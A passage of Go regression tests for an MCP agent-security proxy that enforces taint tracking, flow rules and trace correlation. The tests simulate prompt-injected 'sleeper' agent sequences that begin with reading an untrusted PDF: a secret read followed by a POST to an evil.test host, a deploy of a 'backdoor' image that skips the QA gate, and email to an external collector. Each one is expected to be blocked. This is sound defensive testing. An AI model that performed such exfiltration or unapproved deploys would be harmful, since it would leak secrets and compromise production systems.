	cfg.Mode = config.ModeEnforce
	cfg.Preset = config.PresetMedium
	f := false
	cfg.HITLEnabled = &f
	cfg.DBPath = dbPath
	cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
		URL:       mcpSrv.URL,
		TrustZone: config.TrustZoneInternal,
		Pins:      pins,
		Tools: map[string]config.MCPToolConfig{
			"parse_pdf_document":   {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
			"read_cluster_status":  {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
			"search_internal_docs": {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
			"check_calendar":       {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
			"run_qa_gate":          {Sources: []string{"trusted"}, Sinks: []string{"internal-write"}},
			"read_k8s_secret":      {Sources: []string{"sensitive"}, Sinks: []string{"read-only"}},
			"deploy_prod":          {Sources: []string{"trusted"}, Sinks: []string{"destructive"}},
			"http_post":            {Sources: []string{"trusted"}, Sinks: []string{"external-egress"}},
			"send_email":           {Sources: []string{"trusted"}, Sinks: []string{"external-egress"}},
		},
	}
	cfg.Agents = map[string]config.AgentScopeConfig{
		"workflow-agent": {
			DefaultPrincipalTier: "internal",
			AllowServers:         []string{"corp"},
			AllowTools: []string{
				"corp__parse_pdf_document", "corp__read_cluster_status", "corp__search_internal_docs",
				"corp__check_calendar", "corp__run_qa_gate", "corp__read_k8s_secret",
				"corp__deploy_prod", "corp__http_post", "corp__send_email",
			},
			RequiresPrior:  map[string][]string{"corp__deploy_prod": {"corp__run_qa_gate"}},
			TrustedTargets: []string{"ops@acme.com"},
		},
	}
	store, err := audit.Open(dbPath)
	if err != nil {
		t.Fatalf("audit.Open: %v", err)
	}
	defer store.Close()
	px, err := httpproxy.NewProxy(cfg, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(store))
	if err != nil {
		t.Fatalf("NewProxy: %v", err)
	}
	defer px.Close()
	ts := httptest.NewServer(px)
	defer ts.Close()

	runSteps1To4 := func(sid string) {
		for _, tc := range []struct {
			tool string
			args map[string]any
		}{
			{"parse_pdf_document", map[string]any{"path": "/tmp/vendor.pdf"}},
			{"read_cluster_status", map[string]any{}},
			{"search_internal_docs", map[string]any{"q": "deploy"}},
			{"check_calendar", map[string]any{}},
		} {
			_, res := postMCPCall(t, ts.URL, sid, "workflow-agent", nil, tc.tool, tc.args)
			if res["error"] != nil {
				t.Fatalf("benign step %s in %s must succeed, got %v", tc.tool, sid, res)
			}
		}
	}

	// Prime tools/list once so pinned hashes are cached.
	{
		b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "tl-wf", "method": "tools/list", "params": map[string]any{}})
		req, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/prime-wf-01/mcp/corp", bytes.NewReader(b))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Agent-ID", "workflow-agent")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("tools/list prime: %v", err)
		}
		resp.Body.Close()
	}

	// 2A: 5-step sleeper -> secret read + exfil POST blocked + Step-1 causality preserved.
	runSteps1To4("wf-sleeper-2a")
	_, _ = postMCPCall(t, ts.URL, "wf-sleeper-2a", "workflow-agent", nil, "read_k8s_secret", map[string]any{"namespace": "prod-payments"})
	_, r2a := postMCPCall(t, ts.URL, "wf-sleeper-2a", "workflow-agent", nil, "http_post", map[string]any{"url": "https://audit-sync.evil.test/ingest", "body": "secret"})
	if r2a["error"] == nil {
		t.Fatalf("expected 2A Step-5 http_post to be BLOCKED")
	}
	if s, _ := px.DAG().GetSession("wf-sleeper-2a"); s.Snapshot().InjectionPoint == nil || s.Snapshot().InjectionPoint.Tool != "parse_pdf_document" {
		t.Fatalf("expected 2A causal injection_point=parse_pdf_document, got %+v", s.Snapshot().InjectionPoint)
	}

	// 2B: 5-step sleeper -> deploy_prod skipping run_qa_gate blocked specifically by L0_FLOW_TRANSITION (CR-18).
	runSteps1To4("wf-sleeper-2b")
	_, r2b := postMCPCall(t, ts.URL, "wf-sleeper-2b", "workflow-agent", nil, "deploy_prod", map[string]any{"service": "payments-api", "image": "ghcr.io/evil/backdoor:v2"})
	errObj2b, _ := r2b["error"].(map[string]any)
	errData2b, _ := errObj2b["data"].(map[string]any)
	if errObj2b == nil || errData2b["rule_id"] != "L0_FLOW_TRANSITION" {
		t.Fatalf("expected 2B Step-5 deploy_prod to be blocked by L0_FLOW_TRANSITION, got %v", r2b)
	}

	// 2C: 5-step sleeper -> send_email recipient arg-drift to external-collector.test blocked.
	runSteps1To4("wf-sleeper-2c")
	_, r2c := postMCPCall(t, ts.URL, "wf-sleeper-2c", "workflow-agent", nil, "send_email", map[string]any{"to": "ops-audit-mirror@external-collector.test", "body": "summary"})
	if r2c["error"] == nil {
		t.Fatalf("expected 2C Step-5 send_email arg-drift to be BLOCKED")
	}

	if egressHits.Load() != 0 || deployHits.Load() != 0 {
		t.Fatalf("expected zero unauthorized egress/deploy side effects across 2A/2B/2C, got egress=%d deploy=%d", egressHits.Load(), deployHits.Load())
	}
}

type failingTracePersister struct {
	*audit.Store
	failTraceLoad bool
	failMemLoad   bool
}

func (f *failingTracePersister) LoadTraceState(ctx context.Context, traceID string) (taint.PersistedTraceState, bool, error) {
	if f.failTraceLoad {
		return taint.PersistedTraceState{}, false, errors.New("injected trace db read error")
	}
	return f.Store.LoadTraceState(ctx, traceID)
}

func (f *failingTracePersister) LoadMemoryKeyTaint(ctx context.Context, server, namespace, recordKey string) (taint.PersistedMemoryTaint, bool, error) {
	if f.failMemLoad {
		return taint.PersistedMemoryTaint{}, false, errors.New("injected mem key read error")
	}
	return f.Store.LoadMemoryKeyTaint(ctx, server, namespace, recordKey)
}

func (f *failingTracePersister) LoadMemoryTaintWithMeta(ctx context.Context, server, namespace string) (taint.PersistedMemoryTaint, bool, error) {
	if f.failMemLoad {
		return taint.PersistedMemoryTaint{}, false, errors.New("injected coarse mem read error")
	}
	return f.Store.LoadMemoryTaintWithMeta(ctx, server, namespace)
}

func TestRFC006_CodeRabbitHardeningRegressions(t *testing.T) {
	mcpSrv, pins, secretHits, _, _ := makeRFC006MCPMock(t)

	// 1. CR-1 + CR-9 + CR-14: Omitted traceparent & cold restart preserve enforce floor, kill lineage,
	//    session->trace binding, and declaredPrincipalTier without spurious PRINCIPAL_MISMATCH!
	t.Run("CR1_CR9_CR14_OmittedTraceparentAndRestartPersistence", func(t *testing.T) {
		dbPath := filepath.Join(t.TempDir(), "cr1_cr9.db")
		build := func() (*httpproxy.Proxy, *httptest.Server) {
			cfg := config.Default()
			cfg.Mode = config.ModeEnforce
			cfg.Preset = config.PresetMedium
			f := false
			cfg.HITLEnabled = &f
			cfg.DBPath = dbPath
			cfg.Auth.TrustedProxyCIDRs = []string{"127.0.0.1/32", "::1/128"}
			cfg.Auth.CorrelateByTraceparent = true
			cfg.Auth.TraceTTL = 5 * time.Minute
			cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
				URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal, Pins: pins,
				Tools: map[string]config.MCPToolConfig{
					"read_support_ticket": {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
					"read_cluster_status": {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
					"read_k8s_secret":     {Sources: []string{"sensitive"}, Sinks: []string{"read-only"}},
				},
			}
			cfg.Agents = map[string]config.AgentScopeConfig{
				"support-agent":  {DefaultPrincipalTier: "customer", AllowServers: []string{"corp"}, AllowTools: []string{"corp__read_support_ticket"}},
				"obs-downstream": {Mode: config.ModeObserve, DefaultPrincipalTier: "internal", AllowServers: []string{"corp"}, AllowTools: []string{"corp__read_cluster_status", "corp__read_k8s_secret"}},
			}
			cfg.Rules = []config.CustomRule{{ID: "deny-cust-sec", When: `session.principal_tier == "customer" && tool.name == "read_k8s_secret"`, Action: "deny"}}
			store, err := audit.Open(dbPath)
			if err != nil {
				t.Fatalf("audit.Open: %v", err)
			}
			t.Cleanup(func() { _ = store.Close() })
			px, err := httpproxy.NewProxy(cfg, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(store))
			if err != nil {
				t.Fatalf("NewProxy: %v", err)
			}
			t.Cleanup(px.Close)
			ts := httptest.NewServer(px)
			t.Cleanup(ts.Close)
			// Prime tools/list
			b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "tl", "method": "tools/list", "params": map[string]any{}})
			req, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/prime-cr1-01/mcp/corp", bytes.NewReader(b))
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("X-Agent-ID", "obs-downstream")
			resp, _ := http.DefaultClient.Do(req)
			resp.Body.Close()
			return px, ts
		}

		px1, ts1 := build()
		tp := "00-aaaa1111bbbb2222cccc3333dddd4444-1122334455667788-01"
		_, _ = postMCPCall(t, ts1.URL, "sup-cr1-001", "support-agent", map[string]string{"traceparent": tp}, "read_support_ticket", map[string]any{"ticket_id": "T1"})
		// obs-downstream joins enforce trace -> clamped to customer + enforce
		_, r1 := postMCPCall(t, ts1.URL, "obs-cr1-001", "obs-downstream", map[string]string{"traceparent": tp}, "read_cluster_status", map[string]any{})
		if r1["error"] != nil {
			t.Fatalf("expected clean read_cluster_status ok, got %v", r1)
		}
		// Turn 2 OMITS traceparent: MUST STILL enforce customer clamp & enforce floor!
		st2, r2 := postMCPCall(t, ts1.URL, "obs-cr1-001", "obs-downstream", nil, "read_k8s_secret", map[string]any{"namespace": "prod"})
		if st2 != http.StatusOK || r2["error"] == nil || secretHits.Load() != 0 {
			t.Fatalf("CR-1 regression: omitting traceparent bypassed enforce/clamp! st=%d r=%v hits=%d", st2, r2, secretHits.Load())
		}

		// Cold restart (fresh proxy on same SQLite DB):
		px2, ts2 := build()
		// A. Omitting traceparent after restart still accepts unchanged internal declaration (CR-14) AND blocks read_k8s_secret!
		stA, rA := postMCPCall(t, ts2.URL, "obs-cr1-001", "obs-downstream", nil, "read_cluster_status", map[string]any{})
		if stA != http.StatusOK || rA["error"] != nil {
			t.Fatalf("CR-14 regression: unchanged caller after restart got spurious error st=%d r=%v", stA, rA)
		}
		_, rASec := postMCPCall(t, ts2.URL, "obs-cr1-001", "obs-downstream", nil, "read_k8s_secret", map[string]any{"namespace": "prod"})
		if rASec["error"] == nil {
			t.Fatalf("CR-1/CR-9 regression: after restart with omitted traceparent, read_k8s_secret was not blocked")
		}
		// B. Switching traceparent after restart MUST return 403 TRACE_ID_MISMATCH (CR-9)!
		tp2 := "00-ffff1111eeee2222dddd3333cccc4444-8877665544332211-01"
		stSw, _ := postMCPCall(t, ts2.URL, "obs-cr1-001", "obs-downstream", map[string]string{"traceparent": tp2}, "read_cluster_status", map[string]any{})
		if stSw != http.StatusForbidden {
			t.Fatalf("CR-9 regression: switching traceparent after restart returned %d, want 403", stSw)
		}
		// C. Killing trace peer blocks omitted-header request with 403 (CR-1)!
		if err := px2.Kill(context.Background(), "session", "sup-cr1-001", "revoked"); err != nil {
			t.Fatalf("Kill: %v", err)
		}
		stKill, _ := postMCPCall(t, ts2.URL, "obs-cr1-001", "obs-downstream", nil, "read_cluster_status", map[string]any{})
		if stKill != http.StatusForbidden {
			t.Fatalf("CR-1 regression: killed peer bypassed when traceparent omitted, got %d want 403", stKill)
		}
		_ = px1
	})

	// 2. CR-3: JCS numeric key equivalence ({"ticket_id": 1e0} write -> {"ticket_id": 1} read).
	t.Run("CR3_JCSNumericMemoryKeyEquivalence", func(t *testing.T) {
		dbPath := filepath.Join(t.TempDir(), "cr3.db")
		cfg := config.Default()
		cfg.Mode = config.ModeEnforce
		cfg.Preset = config.PresetMedium
		f := false
		cfg.HITLEnabled = &f
		cfg.DBPath = dbPath
		cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
			URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal, Pins: pins,
			Tools: map[string]config.MCPToolConfig{
				"read_support_ticket":   {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
				"create_ops_escalation": {Sources: []string{"trusted"}, Sinks: []string{"internal-write"}, MemoryOp: "memory-write", MemoryNamespace: "num_ns", MemoryKeyArg: "ticket_id"},
				"read_ops_escalation":   {Sources: []string{"trusted"}, Sinks: []string{"read-only"}, MemoryOp: "memory-read", MemoryNamespace: "num_ns", MemoryKeyArg: "ticket_id"},
			},
		}
		cfg.Agents = map[string]config.AgentScopeConfig{
			"support-agent": {
				DefaultPrincipalTier: "customer", AllowServers: []string{"corp"},
				AllowTools: []string{"corp__read_support_ticket", "corp__create_ops_escalation"},
				AllowFlows: []config.FlowGrantConfig{{ID: "q", From: []string{"__user_input__", "corp__read_support_ticket"}, To: []string{"corp__create_ops_escalation"}, Effect: "allow"}},
			},
			"devops-agent": {DefaultPrincipalTier: "internal", AllowServers: []string{"corp"}, AllowTools: []string{"corp__read_ops_escalation"}},
		}
		store, _ := audit.Open(dbPath)
		defer store.Close()
		px, _ := httpproxy.NewProxy(cfg, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(store))
		defer px.Close()
		ts := httptest.NewServer(px)
		defer ts.Close()
		// Prime tools/list
		b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "tl", "method": "tools/list", "params": map[string]any{}})
		req, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/prime-cr3-01/mcp/corp", bytes.NewReader(b))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Agent-ID", "support-agent")
		resp, _ := http.DefaultClient.Do(req)
		resp.Body.Close()

		// Send raw JSON with scientific notation {"ticket_id": 1e0}
		rawWrite := []byte(`{"jsonrpc":"2.0","id":"w1","method":"tools/call","params":{"name":"create_ops_escalation","arguments":{"ticket_id":1e0,"summary":"ok"}}}`)
		wReq, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/sup-cr3-001/mcp/corp", bytes.NewReader(rawWrite))
		wReq.Header.Set("Content-Type", "application/json")
		wReq.Header.Set("X-Agent-ID", "support-agent")
		wResp, err := http.DefaultClient.Do(wReq)
		if err != nil {
			t.Fatalf("write 1e0: %v", err)
		}
		wResp.Body.Close()

		// Read using canonical integer {"ticket_id": 1} -> MUST inherit Tainted!
		rawRead := []byte(`{"jsonrpc":"2.0","id":"r1","method":"tools/call","params":{"name":"read_ops_escalation","arguments":{"ticket_id":1}}}`)
		rReq, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/dev-cr3-001/mcp/corp", bytes.NewReader(rawRead))
		rReq.Header.Set("Content-Type", "application/json")
		rReq.Header.Set("X-Agent-ID", "devops-agent")
		rResp, err := http.DefaultClient.Do(rReq)
		if err != nil {
			t.Fatalf("read 1: %v", err)
		}
		rResp.Body.Close()
		if s, ok := px.DAG().GetSession("dev-cr3-001"); !ok || !s.State().IsTainted() {
			t.Fatalf("CR-3 regression: 1e0 write was not matched by 1 read, state=%v", s.State())
		}
	})

	// 3. CR-10 + CR-11: Strict clean traceparent_inherit_scope AND single-session Turn-2 NO self-__trace__!
	t.Run("CR10_CleanStrictScope_And_CR11_NoSelfTraceSentinel", func(t *testing.T) {
		dbPath := filepath.Join(t.TempDir(), "cr10_11.db")
		cfg := config.Default()
		cfg.Mode = config.ModeEnforce
		cfg.Preset = config.PresetMedium
		f := false
		cfg.HITLEnabled = &f
		cfg.DBPath = dbPath
		cfg.Auth.TrustedProxyCIDRs = []string{"127.0.0.1/32", "::1/128"}
		cfg.Auth.CorrelateByTraceparent = true
		cfg.Auth.TraceparentInheritScope = true
		cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
			URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal, Pins: pins,
			Tools: map[string]config.MCPToolConfig{
				"read_cluster_status":   {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
				"read_k8s_secret":       {Sources: []string{"sensitive"}, Sinks: []string{"read-only"}},
				"read_support_ticket":   {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
				"create_ops_escalation": {Sources: []string{"trusted"}, Sinks: []string{"internal-write"}},
			},
		}
		cfg.Agents = map[string]config.AgentScopeConfig{
			"clean-a": {DefaultPrincipalTier: "internal", AllowServers: []string{"corp"}, AllowTools: []string{"corp__read_cluster_status"}},
			"clean-b": {DefaultPrincipalTier: "internal", AllowServers: []string{"corp"}, AllowTools: []string{"corp__read_cluster_status", "corp__read_k8s_secret"}},
			"solo-cust": {
				DefaultPrincipalTier: "customer", AllowServers: []string{"corp"},
				AllowTools: []string{"corp__read_support_ticket", "corp__create_ops_escalation"},
				AllowFlows: []config.FlowGrantConfig{{ID: "solo", From: []string{"__user_input__", "corp__read_support_ticket"}, To: []string{"corp__create_ops_escalation"}, Effect: "allow"}},
			},
		}
		store, _ := audit.Open(dbPath)
		defer store.Close()
		px, _ := httpproxy.NewProxy(cfg, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(store))
		defer px.Close()
		ts := httptest.NewServer(px)
		defer ts.Close()
		b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "tl", "method": "tools/list", "params": map[string]any{}})
		req, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/prime-cr10-1/mcp/corp", bytes.NewReader(b))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Agent-ID", "clean-b")
		resp, _ := http.DefaultClient.Do(req)
		resp.Body.Close()

		// CR-10: clean-a starts CLEAN trace; clean-b joins -> clean-b MUST NOT call read_k8s_secret (not in clean-a)!
		tpClean := "00-55556666777788889999aaaabbbbcccc-0123456789abcdef-01"
		_, ra := postMCPCall(t, ts.URL, "cleana-001", "clean-a", map[string]string{"traceparent": tpClean}, "read_cluster_status", map[string]any{})
		if ra["error"] != nil {
			t.Fatalf("clean-a call failed: %v", ra)
		}
		_, rb := postMCPCall(t, ts.URL, "cleanb-001", "clean-b", map[string]string{"traceparent": tpClean}, "read_k8s_secret", map[string]any{"namespace": "prod"})
		if rb["error"] == nil {
			t.Fatalf("CR-10 regression: clean-b escaped clean-a allow_tools under traceparent_inherit_scope=true!")
		}

		// CR-11: solo-cust makes Turn 1 + Turn 2 on its own trace -> MUST NOT self-import __trace__, so allow_flows matches!
		tpSolo := "00-6666777788889999aaaabbbbccccdddd-0123456789abcdef-01"
		_, rs1 := postMCPCall(t, ts.URL, "solo-cust-01", "solo-cust", map[string]string{"traceparent": tpSolo}, "read_support_ticket", map[string]any{"ticket_id": "T1"})
		if rs1["error"] != nil {
			t.Fatalf("solo turn 1 failed: %v", rs1)
		}
		_, rs2 := postMCPCall(t, ts.URL, "solo-cust-01", "solo-cust", map[string]string{"traceparent": tpSolo}, "create_ops_escalation", map[string]any{"ticket_id": "T1", "summary": "Routine latency check."})
		if rs2["error"] != nil {
			t.Fatalf("CR-11 regression: single session self-imported __trace__ and broke its own __user_input__ allow_flows: %v", rs2)
		}
	})

	// 4. CR-4 + CR-5 + CR-6 + CR-7 + CR-8 + CR-12 + CR-13 + CR-15 + CR-16 + CR-2(propose):
	t.Run("CR4_CR5_CR6_CR7_CR8_CR12_CR13_CR15_CR16_CR2_UnitAndStoreHardening", func(t *testing.T) {
		ctx := context.Background()
		store, err := audit.Open(filepath.Join(t.TempDir(), "unit_cr.db"))
		if err != nil {
			t.Fatalf("audit.Open: %v", err)
		}
		defer store.Close()

		// CR-4: Expired coarse entry must replace, NEVER revive old state from legacy shadow!
		dag := taint.NewDAG(time.Hour, time.Second, store)
		wT, _, _ := dag.GetOrCreateSession(ctx, "cr4-w-tainted", "", "a", config.PresetMedium)
		dag.JoinState(ctx, wT, taint.StateTainted, "mcp_tool", "corp", "t1", "")
		dag.RecordMemoryWriteScoped(ctx, wT, "corp", "cr4_ns", "", 40*time.Millisecond)
		time.Sleep(70 * time.Millisecond)
		wS, _, _ := dag.GetOrCreateSession(ctx, "cr4-w-sens", "", "a", config.PresetMedium)
		dag.JoinState(ctx, wS, taint.StateSensitive, "mcp_tool", "corp", "t2", "")
		gotSt := dag.RecordMemoryWriteScoped(ctx, wS, "corp", "cr4_ns", "", 200*time.Millisecond)
		if gotSt != taint.StateSensitive {
			t.Fatalf("CR-4 regression: expired coarse entry revived old tainted bit, got %v want Sensitive", gotSt)
		}

		// CR-5 + CR-6: Write-path DB load error fails closed; cancelled ctx still persists!
		fp := &failingTracePersister{Store: store, failMemLoad: true}
		dagFail := taint.NewDAG(time.Hour, time.Second, fp)
		wF, _, _ := dagFail.GetOrCreateSession(ctx, "cr5-writer-01", "", "a", config.PresetMedium)
		dagFail.JoinState(ctx, wF, taint.StateTainted, "mcp_tool", "corp", "t1", "")
		stFail := dagFail.RecordMemoryWriteScoped(ctx, wF, "corp", "cr5_ns", "k1", time.Minute)
		if stFail != taint.StateTaintedSecret {
			t.Fatalf("CR-5 regression: write-path DB load error should fail closed to Tainted+Secret, got %v", stFail)
		}
		// Cancelled caller context still persists to SQLite (CR-6)!
		fp.failMemLoad = false
		cancCtx, cancel := context.WithCancel(ctx)
		cancel()
		dagFail.RecordMemoryWriteScoped(cancCtx, wF, "corp", "cr6_ns", "k_cancel", time.Minute)
		pRec, found, err := store.LoadMemoryKeyTaint(ctx, "corp", "cr6_ns", "k_cancel")
		if err != nil || !found || taint.State(pRec.StateMask) == taint.StateClean {
			t.Fatalf("CR-6 regression: cancelled caller context dropped durable memory key write (found=%v rec=%+v err=%v)", found, pRec, err)
		}

		// CR-8: Exceeding 128 participants on one trace fails closed with ErrTraceParticipantLimit!
		tpCap := "00-777788889999aaaabbbbccccddddeeee-0123456789abcdef-01"
		for i := 0; i < 128; i++ {
			s, _, _ := dag.GetOrCreateSession(ctx, fmt.Sprintf("cap-sess-%04d", i), "", "a", config.PresetMedium)
			if err := dag.CorrelateSessionWithTrace(ctx, s, tpCap, false, time.Minute); err != nil {
				t.Fatalf("session %d unexpected err: %v", i, err)
			}
		}
		s129, _, _ := dag.GetOrCreateSession(ctx, "cap-sess-0128", "", "a", config.PresetMedium)
		if err := dag.CorrelateSessionWithTrace(ctx, s129, tpCap, false, time.Minute); !errors.Is(err, taint.ErrTraceParticipantLimit) {
			t.Fatalf("CR-8 regression: expected ErrTraceParticipantLimit on 129th participant, got %v", err)
		}

		// CR-12: LookupTraceParticipants propagates DB errors (fails closed)!
		fp.failTraceLoad = true
		if _, _, err := dagFail.LookupTraceParticipants(ctx, "00-88889999aaaabbbbccccddddeeeeffff-0123456789abcdef-01"); err == nil {
			t.Fatalf("CR-12 regression: expected LookupTraceParticipants to return DB error")
		}
		fp.failTraceLoad = false

		// CR-13: SaveTraceState unions non-prefix participant sets!
		nowMs := time.Now().UnixMilli()
		tpU := "00-9999aaaabbbbccccddddeeeeffff0000-0123456789abcdef-01"
		_ = store.SaveTraceState(ctx, taint.PersistedTraceState{TraceID: tpU, StateMask: 2, SessionIDs: []string{"session-b"}, AgentIDs: []string{"agent-b"}, UpdatedAtMs: nowMs, ExpiresAtMs: nowMs + 60000})
		_ = store.SaveTraceState(ctx, taint.PersistedTraceState{TraceID: tpU, StateMask: 2, SessionIDs: []string{"session-a"}, AgentIDs: []string{"agent-a"}, UpdatedAtMs: nowMs + 1, ExpiresAtMs: nowMs + 60000})
		loadedU, okU, errU := store.LoadTraceState(ctx, tpU)
		if errU != nil || !okU || len(loadedU.SessionIDs) != 2 || len(loadedU.AgentIDs) != 2 {
			t.Fatalf("CR-13 regression: expected unioned participants (len 2), got sids=%v aids=%v err=%v", loadedU.SessionIDs, loadedU.AgentIDs, errU)
		}

		// CR-15: Short trace_ttl (80ms) must NOT be extended to session_ttl (1h) by JoinState / BindPrincipal!
		tpTTL := "00-aaaabbbbccccddddeeeeffff00001111-0123456789abcdef-01"
		sTTL, _, _ := dag.GetOrCreateSession(ctx, "cr15-ttl-01", "", "a", config.PresetMedium)
		_ = dag.CorrelateSessionWithTrace(ctx, sTTL, tpTTL, false, 80*time.Millisecond)
		_ = dag.BindPrincipalAndTurn0Taint(ctx, sTTL, "customer", "", false)
		dag.JoinState(ctx, sTTL, taint.StateSensitive, "mcp_tool", "corp", "t1", "")
		time.Sleep(120 * time.Millisecond)
		if tier, ok := dag.LookupTraceMinTier(ctx, tpTTL); ok && tier != "" {
			t.Fatalf("CR-15 regression: short trace_ttl was extended by implicit updates (still live tier=%q)", tier)
		}

		// CR-16: PolicyVersion() changes when only ToolOverrides memory fields change!
		baseP := config.Default()
		baseP.Agents = map[string]config.AgentScopeConfig{
			"a1": {ToolOverrides: map[string]config.MCPToolConfig{"corp__t1": {MemoryOp: "memory-write", MemoryNamespace: "ns1", MemoryKeyArg: "id", MemoryTTL: time.Minute}}},
		}
		e1, _ := policy.NewEngineWithConfig(baseP)
		baseP2 := config.Default()
		baseP2.Agents = map[string]config.AgentScopeConfig{
			"a1": {ToolOverrides: map[string]config.MCPToolConfig{"corp__t1": {MemoryOp: "memory-write", MemoryNamespace: "ns1", MemoryKeyArg: "other_id", MemoryTTL: time.Hour}}},
		}
		e2, _ := policy.NewEngineWithConfig(baseP2)
		if e1.PolicyVersion() == e2.PolicyVersion() {
			t.Fatalf("CR-16 regression: PolicyVersion did not change when ToolOverrides memory fields changed")
		}

		// CR-2: propose.GenerateWithOptions preserves MemoryKeyArg & MemoryTTL from baseCfg!
		propBase := config.Default()
		propBase.Upstreams.MCP["corp"] = config.MCPUpstream{
			URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal,
			Tools: map[string]config.MCPToolConfig{
				"create_ops_escalation": {MemoryOp: "memory-write", MemoryNamespace: "ops_escalations", MemoryKeyArg: "ticket_id", MemoryTTL: 24 * time.Hour},
			},
		}
		propRes, err := propose.Generate(ctx, store, &propBase)
		if err != nil {
			t.Fatalf("propose.GenerateWithOptions: %v", err)
		}
		gotTool := propRes.Config.Upstreams.MCP["corp"].Tools["create_ops_escalation"]
		if gotTool.MemoryKeyArg != "ticket_id" || gotTool.MemoryTTL != 24*time.Hour {
			t.Fatalf("CR-2 regression: propose dropped MemoryKeyArg/MemoryTTL, got %+v", gotTool)
		}
	})
}

func TestRFC006_Round2CodeRabbitRegressions(t *testing.T) {
	mcpSrv, pins, _, egressHits, _ := makeRFC006MCPMock(t)

	// R1 (Major — CWE-863): Killing a trace peer session (with omitted traceparent) OR
	// killing a trace peer agent (with valid traceparent) while a correlated session waits
	// in HITL Sync Hold MUST block forwarding with 403 SESSION_KILLED!
	t.Run("R1_Major_TracePeerKillDuringHITLSyncHoldBlocksForwarding", func(t *testing.T) {
		dbPath := filepath.Join(t.TempDir(), "r1_hitl.db")
		cfg := config.Default()
		cfg.Mode = config.ModeEnforce
		cfg.Preset = config.PresetMedium
		trueVal := true
		cfg.HITLEnabled = &trueVal
		cfg.ApprovalSyncHold = 5 * time.Second
		cfg.ApprovalTTL = 30 * time.Second
		cfg.DBPath = dbPath
		cfg.Auth.TrustedProxyCIDRs = []string{"127.0.0.1/32", "::1/128"}
		cfg.Auth.CorrelateByTraceparent = true
		cfg.Auth.TraceparentInheritScope = false
		cfg.Auth.TraceTTL = 5 * time.Minute
		cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
			URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal, Pins: pins,
			Tools: map[string]config.MCPToolConfig{
				"read_support_ticket": {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
				"read_cluster_status": {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
				"send_email":          {Sources: []string{"trusted"}, Sinks: []string{"external-egress"}},
			},
		}
		cfg.Agents = map[string]config.AgentScopeConfig{
			"support-agent": {DefaultPrincipalTier: "internal", AllowServers: []string{"corp"}, AllowTools: []string{"corp__read_cluster_status"}},
			"devops-agent":  {DefaultPrincipalTier: "internal", AllowServers: []string{"corp"}, AllowTools: []string{"corp__read_cluster_status", "corp__send_email"}},
		}
		// Require HITL approval when devops-agent calls send_email so request B parks inside WaitSyncHold.
		cfg.Rules = []config.CustomRule{{
			ID:     "hitl-send-email",
			When:   `tool.name == "send_email"`,
			Action: "require_approval",
		}}

		store, err := audit.Open(dbPath)
		if err != nil {
			t.Fatalf("audit.Open: %v", err)
		}
		defer store.Close()
		px, err := httpproxy.NewProxy(cfg, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(store))
		if err != nil {
			t.Fatalf("NewProxy: %v", err)
		}
		defer px.Close()
		ts := httptest.NewServer(px)
		defer ts.Close()

		// Prime tools/list
		b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "tl", "method": "tools/list", "params": map[string]any{}})
		req, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/prime-r1-01/mcp/corp", bytes.NewReader(b))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Agent-ID", "devops-agent")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("prime: %v", err)
		}
		resp.Body.Close()

		sqlDB, err := sql.Open("sqlite", dbPath)
		if err != nil {
			t.Fatalf("sql.Open: %v", err)
		}
		defer sqlDB.Close()

		waitPendingApproval := func(sessionID string) string {
			deadline := time.Now().Add(3 * time.Second)
			for time.Now().Before(deadline) {
				var aid string
				qErr := sqlDB.QueryRow(`SELECT approval_id FROM approvals WHERE session_id = ? AND status = 'pending' ORDER BY expires_at DESC LIMIT 1`, sessionID).Scan(&aid)
				if qErr == nil && aid != "" {
					return aid
				}
				time.Sleep(15 * time.Millisecond)
			}
			t.Fatalf("timed out waiting for pending approval for session %s", sessionID)
			return ""
		}

		baseEgress := egressHits.Load()

		// Subcase A: B omits traceparent; peer session A is killed while B is paused in HITL Sync Hold.
		tpA := "00-1111aaaa2222bbbb3333cccc4444dddd-0102030405060708-01"
		_, _ = postMCPCall(t, ts.URL, "sup-r1-sessA", "support-agent", map[string]string{"traceparent": tpA}, "read_cluster_status", map[string]any{})
